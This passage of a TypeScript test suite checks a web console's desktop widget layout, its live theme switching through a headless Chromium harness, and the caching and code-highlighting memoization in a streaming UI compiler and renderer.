  // Widget headers reserve right-side clearance for two 24px action buttons (52px + 7px inset)
  assert.ok(readCssPxProp(stageCss, '.hi0-dwidget__head-row', 'padding-right') >= 48);
  assert.ok(readCssPxProp(stageCss, '.hi0-dwidget__stat-head', 'padding-right') >= 48);
  assert.ok(readCssPxProp(stageCss, '.hi0-dwidget__title', 'padding-right') >= 48);

  // App.tsx includes companionDrawerOpen in DesktopWidgetLayer receded prop
  assert.match(
    appSrc,
    /<DesktopWidgetLayer[\s\S]*?receded=\{\s*[\s\S]*?\bcompanionDrawerOpen\b[\s\S]*?\}/,
    'Expected DesktopWidgetLayer receded prop to include companionDrawerOpen',
  );
});

test('DesktopWidgetLayer observes data-theme switches for tone=auto custom-html widgets while keeping explicit dark/light tones unchanged', async (t) => {
  const { DesktopWidgetLayer } = await import('../src/managed-agent/DesktopWidgetLayer');
  const widgetLayerSrc = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/DesktopWidgetLayer.tsx'),
    'utf8',
  );

  const themeHookSrc = readFileSync(
    resolve(consoleRoot, 'src/lib/use-document-theme.ts'),
    'utf8',
  );

  assert.match(widgetLayerSrc, /useDocumentTheme\(/);
  assert.doesNotMatch(widgetLayerSrc, /new MutationObserver\(/);
  assert.match(themeHookSrc, /new MutationObserver\(/);
  assert.match(themeHookSrc, /attributeFilter:\s*\['data-theme',\s*'data-hi0-theme'\]/);
  assert.match(themeHookSrc, /observer\.disconnect\(\)/);

  // SSR guard: rendering without document/MutationObserver succeeds and respects explicit tones
  const ssrHtml = renderToStaticMarkup(
    React.createElement(DesktopWidgetLayer, {
      widgets: [
        { id: 'auto-w', kind: 'custom-html', slot: 'middle-left', tone: 'auto', html: '<p>Auto</p>', updatedAt: 1 },
        { id: 'dark-w', kind: 'custom-html', slot: 'bottom-left', tone: 'dark', html: '<p>Dark</p>', updatedAt: 1 },
        { id: 'light-w', kind: 'custom-html', slot: 'top-right', tone: 'light', html: '<p>Light</p>', updatedAt: 1 },
      ],
      waylandReady: true,
      openWindowCount: 0,
      outputsCount: 0,
      onRemoveWidget: () => undefined,
      onClearWidgets: () => undefined,
      onLaunchBrowser: () => undefined,
      onLaunchTerminal: () => undefined,
      onOpenOutputs: () => undefined,
      onOpenWallpapers: () => undefined,
      onOpenSettings: () => undefined,
      onOpenAllApps: () => undefined,
      onLaunchAppById: () => undefined,
      onOpenUrl: () => undefined,
    }),
  );
  assert.match(ssrHtml, /data-widget-id="auto-w"[\s\S]*?color:\s*#111318/);
  assert.match(ssrHtml, /data-widget-id="dark-w"[\s\S]*?color:\s*#eaf0f7/);
  assert.match(ssrHtml, /data-widget-id="light-w"[\s\S]*?color:\s*#111318/);

  const chromeBin = findChromiumBinary();
  if (!chromeBin) {
    t.skip('No Chrome/Chromium binary available for live MutationObserver verification');
    return;
  }

  const harnessCode = `
import React from 'react';
import { createRoot } from 'react-dom/client';
import '/src/managed-agent/managed-stage.css';
import { DesktopWidgetLayer } from '/src/managed-agent/DesktopWidgetLayer.tsx';

document.documentElement.dataset.theme = 'light';

const noop = () => undefined;
const widgets = [
  { id: 'auto-w', kind: 'custom-html', slot: 'middle-left', tone: 'auto', title: 'Auto Widget', html: '<p>Auto</p>', updatedAt: 1 },
  { id: 'dark-w', kind: 'custom-html', slot: 'bottom-left', tone: 'dark', title: 'Dark Widget', html: '<p>Dark</p>', updatedAt: 1 },
  { id: 'light-w', kind: 'custom-html', slot: 'top-right', tone: 'light', title: 'Light Widget', html: '<p>Light</p>', updatedAt: 1 },
];

createRoot(document.getElementById('root')).render(
  <div style={{ position: 'relative', width: '1280px', height: '800px' }}>
    <DesktopWidgetLayer
      widgets={widgets}
      waylandReady
      openWindowCount={1}
      outputsCount={1}
      onRemoveWidget={noop}
      onClearWidgets={noop}
      onLaunchBrowser={noop}
      onLaunchTerminal={noop}
      onOpenOutputs={noop}
      onOpenWallpapers={noop}
      onOpenSettings={noop}
      onOpenAllApps={noop}
      onLaunchAppById={noop}
      onOpenUrl={noop}
    />
  </div>
);
window.__widgetThemeHarnessReady = true;
`;

  const vite = await startIsolatedViteServer({
    root: consoleRoot,
    prefix: 'hi0-vite-widget-theme-',
    optimizeDeps: {
      entries: ['src/managed-agent/DesktopWidgetLayer.tsx'],
    },
    plugins: [
      {
        name: 'widget-theme-observer-test-harness',
        enforce: 'pre',
        configureServer(server) {
          server.middlewares.use(async (req, res, next) => {
            if (req.url === '/__widget_theme_test__.html') {
              const rawHtml =
                '<!doctype html><html><body style="margin:0"><div id="root"></div><script type="module" src="/__widget_theme_test__.tsx"></script></body></html>';
              const html = await server.transformIndexHtml(req.url, rawHtml);
              res.setHeader('Content-Type', 'text/html; charset=utf-8');
              res.end(html);
              return;
            }
            next();
          });
        },
        resolveId(id) {
          if (id === '/__widget_theme_test__.tsx') return '/__widget_theme_test__.tsx';
          return null;
        },
        load(id) {
          if (id === '/__widget_theme_test__.tsx') return harnessCode;
          return null;
        },
      },
    ],
  });

  let chrome: Awaited<ReturnType<typeof launchHeadlessChromium>> | null = null;
  let ws: WebSocket | null = null;

  try {
    const baseUrl = vite.baseUrl;

    chrome = await launchHeadlessChromium({
      chromePath: chromeBin,
      windowSize: '1280,800',
      url: `${baseUrl}/__widget_theme_test__.html`,
      prefix: 'hi0-widget-theme-test-',
    });

    ws = new WebSocket(chrome.pageWebSocketUrl);
    let nextId = 1;
    const pending = new Map<number, { resolve: (v: unknown) => void; reject: (e: Error) => void }>();
    ws.addEventListener('message', (ev) => {
      const msg = JSON.parse(String(ev.data)) as {
        id?: number;
        result?: unknown;
        error?: { message?: string };
      };
      if (typeof msg.id === 'number') {
        const entry = pending.get(msg.id);
        if (entry) {
          pending.delete(msg.id);
          if (msg.error) entry.reject(new Error(msg.error.message || 'CDP error'));
          else entry.resolve(msg.result);
        }
      }
    });
    await new Promise<void>((res, rej) => {
      const timer = setTimeout(() => rej(new Error('CDP connect timeout')), 10_000);
      ws!.addEventListener('open', () => {
        clearTimeout(timer);
        res();
      });
      ws!.addEventListener('error', (err) => {
        clearTimeout(timer);
        rej(new Error(`CDP error: ${String(err)}`));
      });
    });

    const evalInPage = async <T = unknown>(expression: string): Promise<T> => {
      const id = nextId++;
      const res = await new Promise<{
        result?: { value?: T };
        exceptionDetails?: { text?: string; exception?: { description?: string } };
      }>((resP, rejP) => {
        const timer = setTimeout(() => {
          pending.delete(id);
          rejP(new Error('CDP Runtime.evaluate timeout'));
        }, 10_000);
        pending.set(id, {
          resolve: (v) => {
            clearTimeout(timer);
            resP(v as { result?: { value?: T }; exceptionDetails?: { text?: string; exception?: { description?: string } } });
          },
          reject: (e) => {
            clearTimeout(timer);
            rejP(e);
          },
        });
        ws!.send(
          JSON.stringify({
            id,
            method: 'Runtime.evaluate',
            params: { expression, awaitPromise: true, returnByValue: true },
          }),
        );
      });
      if (res.exceptionDetails) {
        throw new Error(res.exceptionDetails.exception?.description || res.exceptionDetails.text || 'Eval error');
      }
      return res.result?.value as T;
    };

    await waitForCondition(
      () => evalInPage<boolean>('Boolean(window.__widgetThemeHarnessReady && document.querySelector("[data-widget-id=auto-w] iframe"))'),
      (ready) => ready === true,
      10_000,
    );

    const readWidgetSrcDocs = () =>
      evalInPage<{ auto: string; dark: string; light: string }>(`(() => ({
        auto: document.querySelector('[data-widget-id="auto-w"] iframe')?.getAttribute('srcdoc') || '',
        dark: document.querySelector('[data-widget-id="dark-w"] iframe')?.getAttribute('srcdoc') || '',
        light: document.querySelector('[data-widget-id="light-w"] iframe')?.getAttribute('srcdoc') || '',
      }))()`);

    // Initial light theme
    const lightDocs = await readWidgetSrcDocs();
    assert.match(lightDocs.auto, /color:\s*#111318/);
    assert.match(lightDocs.dark, /color:\s*#eaf0f7/);
    assert.match(lightDocs.light, /color:\s*#111318/);

    // Live switch to dark theme: only tone="auto" updates
    await evalInPage<void>(`document.documentElement.dataset.theme = 'dark'`);
    const darkDocs = await waitForCondition(
      readWidgetSrcDocs,
      (docs) => /color:\s*#eaf0f7/.test(docs.auto),
      4000,
    );
    assert.match(darkDocs.auto, /color:\s*#eaf0f7/);
    assert.match(darkDocs.auto, /\.muted\s*\{\s*color:\s*#92a2b4;/);
    assert.match(darkDocs.dark, /color:\s*#eaf0f7/);
    assert.match(darkDocs.light, /color:\s*#111318/);

    // Live switch back to light theme: only tone="auto" reverts
    await evalInPage<void>(`document.documentElement.dataset.theme = 'light'`);
    const revertedDocs = await waitForCondition(
      readWidgetSrcDocs,
      (docs) => /color:\s*#111318/.test(docs.auto),
      4000,
    );
    assert.match(revertedDocs.auto, /color:\s*#111318/);
    assert.match(revertedDocs.auto, /\.muted\s*\{\s*color:\s*#525866;/);
    assert.match(revertedDocs.dark, /color:\s*#eaf0f7/);
    assert.match(revertedDocs.light, /color:\s*#111318/);

    // Verify computed slot layout clears reset pill and default left cards without left/right overlap
    const rects = await evalInPage<{
      resetBottom: number;
      topRightTop: number;
      middleLeftLeft: number;
      middleLeftRight: number;
      bottomLeftLeft: number;
      topRightLeft: number;
    }>(`(() => {
      const pill = document.querySelector('.hi0-dwidget-reset-pill').getBoundingClientRect();
      const topRight = document.querySelector('.hi0-dwidget-slot--top-right').getBoundingClientRect();
      const middleLeft = document.querySelector('.hi0-dwidget-slot--middle-left').getBoundingClientRect();
      const bottomLeft = document.querySelector('.hi0-dwidget-slot--bottom-left').getBoundingClientRect();
      return {
        resetBottom: pill.bottom,
        topRightTop: topRight.top,
        middleLeftLeft: middleLeft.left,
        middleLeftRight: middleLeft.right,
        bottomLeftLeft: bottomLeft.left,
        topRightLeft: topRight.left,
      };
    })()`);
    assert.ok(rects.topRightTop >= rects.resetBottom + 12, `Expected top-right (${rects.topRightTop}) >= reset pill bottom (${rects.resetBottom}) + 12`);
    assert.equal(rects.middleLeftLeft, 84);
    assert.equal(rects.bottomLeftLeft, 84);
    assert.ok(rects.middleLeftRight < rects.topRightLeft, `Expected left column right (${rects.middleLeftRight}) < right column left (${rects.topRightLeft})`);
  } finally {
    try {
      ws?.close();
    } catch {
      // ignore
    }
    chrome?.cleanup();
    await vite.close();
  }
});

test('syncHi0UiScopeDefaults preserves touchedKeys and skips walking unchanged subtrees across streaming chunks', async () => {
  const { setLocale } = await import('../src/i18n');
  const {
    createStreamingHi0UiCompiler,
    getHi0UiScopeState,
    resetHi0UiStateStoreForTest,
    setHi0UiScopeValue,
    syncHi0UiScopeDefaults,
  } = await import('../src/managed-agent/intelligent-ui-compiler');
  const { IntelligentUiRenderer } = await import('../src/managed-agent/IntelligentUiRenderer');

  await setLocale('en', { persist: false, syncStorage: false });
  resetHi0UiStateStoreForTest();

  const fullPayload = JSON.stringify({
    version: 1,
    id: 'scope-cache-test',
    title: 'Scope Cache Regression',
    root: {
      type: 'stack',
      gap: 'md',
      children: [
        {
          type: 'card',
          title: 'Static Completed Card',
          children: [
            { type: 'metric', label: 'Throughput', value: 120, unit: 'ops/s' },
            { type: 'text', content: 'Completed static content' },
          ],
        },
        {
          type: 'slider',
          stateKey: 'workers',
          label: 'Workers',
          min: 1,
          max: 16,
          defaultValue: 4,
        },
        {
          type: 'toggle',
          stateKey: 'autoscale',
          label: 'Auto-scale',
          defaultValue: true,
        },
      ],
    },
  });

  const compiler = createStreamingHi0UiCompiler();
  const scopeKey = 'inline:id:scope-cache-test';

  // Chunk 1: card + slider completed, toggle not yet complete
  const split1 = fullPayload.indexOf('"autoscale"') - 15;
  const compiled1 = compiler.compile(fullPayload.slice(0, split1), { fenceClosed: false });
  assert.equal(compiled1.ok, true);
  const doc1 = compiled1.document!;
  assert.equal(doc1.root.type, 'stack');

  const state1 = syncHi0UiScopeDefaults(scopeKey, doc1);
  assert.equal(state1.workers, 4);
  assert.equal(state1.autoscale, undefined);

  // Calling syncHi0UiScopeDefaults again with the exact same document reference returns the same state object
  assert.equal(syncHi0UiScopeDefaults(scopeKey, doc1), state1);

  // User interacts with the slider -> marks 'workers' as touched
  setHi0UiScopeValue(scopeKey, 'workers', 12);
  assert.equal(getHi0UiScopeState(scopeKey).workers, 12);

  // Instrument the closed static card's `children` getter to verify it is NOT re-walked on chunk 2
  const staticCard = doc1.root.children[0]!;
  assert.equal(staticCard.type, 'card');
  const origChildren = staticCard.children;
  let cardChildrenReads = 0;
  Object.defineProperty(staticCard, 'children', {
    configurable: true,
    enumerable: true,
    get() {
      cardChildrenReads += 1;
      return origChildren;
    },
  });

  try {
    // Chunk 2: toggle arrives while closed card keeps exact object identity
    const compiled2 = compiler.compile(fullPayload, { fenceClosed: true });
    assert.equal(compiled2.ok, true);
    const doc2 = compiled2.document!;
    assert.equal(doc2.root.type, 'stack');
    assert.equal(doc2.root.children[0], staticCard, 'Closed card should keep identical reference');

    const state2 = syncHi0UiScopeDefaults(scopeKey, doc2);
    assert.equal(cardChildrenReads, 0, 'Unchanged closed subtree must not be re-walked by syncHi0UiScopeDefaults');
    assert.equal(state2.workers, 12, 'touchedKeys must preserve user slider edit across streaming chunks');
    assert.equal(state2.autoscale, true, 'Newly streamed toggle default must be merged into scope');
  } finally {
    Object.defineProperty(staticCard, 'children', {
      configurable: true,
      enumerable: true,
      writable: true,
      value: origChildren,
    });
  }

  // Verify memoized IntelligentUiRenderer renders the finalized document cleanly and omits empty suppressed stacks
  const renderedHtml = renderToStaticMarkup(
    React.createElement(IntelligentUiRenderer, {
      document: compiler.compile(fullPayload, { fenceClosed: true }).document!,
      scopeKey,
      surface: 'inline',
      streaming: false,
    }),
  );
  assert.match(renderedHtml, /Static Completed Card/);
  assert.match(renderedHtml, /Auto-scale/);
  assert.match(renderedHtml, /value="12"/);

  const suppressedOnlyDoc = compiler.compile(
    JSON.stringify({
      version: 1,
      id: 'suppressed-only',
      title: 'Canvas Card',
      root: {
        type: 'stack',
        children: [
          { type: 'action-button', label: 'Ask', intent: 'send_prompt', prompt: 'Hi' },
        ],
      },
    }),
    { fenceClosed: true },
  ).document!;
  const canvasHtml = renderToStaticMarkup(
    React.createElement(IntelligentUiRenderer, {
      document: suppressedOnlyDoc,
      scopeKey: 'canvas:suppressed-only',
      surface: 'canvas',
      streaming: false,
    }),
  );
  assert.doesNotMatch(canvasHtml, /hi0-iui__stack/, 'Empty stack containing only suppressed send_prompt buttons must not render');
});

test('IntelligentUiRenderer memoizes highlighted code blocks and preserves identical syntax markup across card state updates', async () => {
  const { setLocale } = await import('../src/i18n');
  const {
    compileStreamingHi0Ui,
    resetHi0UiStateStoreForTest,
    setHi0UiScopeValue,
  } = await import('../src/managed-agent/intelligent-ui-compiler');
  const { IntelligentUiRenderer } = await import('../src/managed-agent/IntelligentUiRenderer');
  const { renderHighlightedCode } = await import('../src/native-apps/editor-render');

  await setLocale('en', { persist: false, syncStorage: false });
  resetHi0UiStateStoreForTest();

  const rendererSrc = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/IntelligentUiRenderer.tsx'),
    'utf8',
  );
  assert.match(
    rendererSrc,
    /const MemoizedHi0UiCodeBlock = memo\(function Hi0UiCodeBlock\([\s\S]*?useMemo\([\s\S]*?\(code \? renderHighlightedCode\(code,\s*parseCodeLanguage\(language\)\) : null\),[\s\S]*?\[code,\s*language\]/,
    'IntelligentUiRenderer must wrap code highlighting in a React.memo component using useMemo([code, language])',
  );
  assert.match(
    rendererSrc,
    /case 'code':\r?\n\s*return <MemoizedHi0UiCodeBlock key=\{pathKey\} code=\{node\.code\} language=\{node\.language\} \/>;/,
    'IntelligentUiRenderer code branch must delegate to MemoizedHi0UiCodeBlock',
  );

  const sampleCode = 'export function total(n: number) {\n  return n * 2;\n}';
  const compiled = compileStreamingHi0Ui(
    JSON.stringify({
      version: 1,
      id: 'memo-code-card',
      title: 'Code Card',
      root: {
        type: 'stack',
        children: [
          { type: 'toggle', stateKey: 'enabled', label: 'Enabled', defaultValue: false },
          { type: 'code', language: 'typescript', code: sampleCode },
          { type: 'code', language: 'typescript', code: '' },
        ],
      },
    }),
    { fenceClosed: true },
  );
  assert.equal(compiled.ok, true);
  const scopeKey = 'inline:id:memo-code-card';

  const expectedCodeHtml = renderToStaticMarkup(
    React.createElement(
      'pre',
      { className: 'hi0-iui__code' },
      React.createElement('code', null, renderHighlightedCode(sampleCode, 'typescript')),
    ),
  );

  const htmlBefore = renderToStaticMarkup(
    React.createElement(IntelligentUiRenderer, {
      document: compiled.document!,
      scopeKey,
      surface: 'inline',
      streaming: false,
    }),
  );
  assert.ok(
    htmlBefore.includes(expectedCodeHtml),
    'MemoizedHi0UiCodeBlock must render identical highlighted markup to renderHighlightedCode',
  );
  assert.ok(
    htmlBefore.includes('<pre class="hi0-iui__code"><code></code></pre>'),
    'Empty code block must render empty <code> without invoking syntax highlighting',
  );

  // Unrelated sibling state update preserves identical highlighted code block markup
  setHi0UiScopeValue(scopeKey, 'enabled', true);
  const htmlAfter = renderToStaticMarkup(
    React.createElement(IntelligentUiRenderer, {
      document: compiled.document!,
      scopeKey,
      surface: 'inline',
      streaming: false,
    }),
  );
  assert.ok(
    htmlAfter.includes(expectedCodeHtml),
    'Highlighted code markup must remain identical after unrelated card state update',
  );
});


